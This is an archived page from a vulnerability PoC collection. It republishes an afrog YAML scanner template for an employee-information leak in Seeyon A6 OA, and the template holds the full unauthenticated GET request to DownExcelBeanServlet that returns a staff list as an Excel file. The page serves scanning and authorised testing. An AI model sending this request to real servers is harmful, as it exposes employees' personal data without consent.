---
title: 'seeyon-a6-employee-info-leak: seeyon a6 employee info leak'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: seeyon a6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-a6-employee-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/JUkYcvDlXckAAbEcatLwkOU9IUojwcBrYt7xEoWKhe-kf7Y9KIcsEv3YEd5q4TJatw1RXMbhtK5SeroOF1tFb5WXMz0
references:
- https://github.com/emadshanab/Goby-POC4/blob/main/Seeyon_OA_A6_DownExcelBeanServlet_User_information_leakage.json
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-initdata-exposure.yaml
- https://github.com/zhibx/fscan-Intranet
- https://mygit.osfipin.com/release/51966753
- https://github.com/projectdiscovery/nuclei-templates
---

# seeyon-a6-employee-info-leak: seeyon a6 employee info leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JUkYcvDlXckAAbEcatLwkOU9IUojwcBrYt7xEoWKhe-kf7Y9KIcsEv3YEd5q4TJatw1RXMbhtK5SeroOF1tFb5WXMz0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeyon a6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="Seeyon-A6"

## PoC

```yaml
id: seeyon-a6-employee-info-leak

info:
  name: seeyon a6 employee info leak
  author: sakura404x
  severity: high
  verified: true
  description: |-
    app="Seeyon-A6"
  tags: seeyon,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /yyoa/DownExcelBeanServlet?contenttype=username&contentvalue=&state=1&per_id=0
    expression: response.status == 200 && response.body.bcontains(b"[Content_Types].xml") && response.body.bcontains(b"Excel.Sheet")
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-a6-employee-info-leak-seeyon-a6-employee-info-leak.yaml`](../../pocs/2025/2025_seeyon-a6-employee-info-leak-seeyon-a6-employee-info-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/seeyon-a6-employee-info-leak.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/Seeyon_OA_A6_DownExcelBeanServlet_User_information_leakage.json
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-initdata-exposure.yaml
- https://github.com/zhibx/fscan-Intranet
- https://mygit.osfipin.com/release/51966753
- https://github.com/projectdiscovery/nuclei-templates
